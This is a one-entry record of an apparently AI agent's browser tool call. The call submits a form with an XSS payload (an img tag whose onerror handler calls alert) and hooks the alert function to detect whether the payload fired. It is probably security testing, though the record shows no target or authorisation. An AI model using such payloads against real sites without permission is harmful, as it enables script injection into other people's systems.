# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"use_browser","directly_call_tool_params":{"js":"document.querySelector(\"input[name='name']\").value = \"\u003cimg src=x onerror=alert('XSS')\u003e\"; var f = document.querySelector(\"form\"); var s = document.createElement(\"script\"); s.textContent = \"alert = function(m){ window.__alerted = m; return m; };\"; document.head.appendChild(s); f.submit(); \"submitted\"","op":"eval"},"identifier":"submit_xss_hooked"}
```

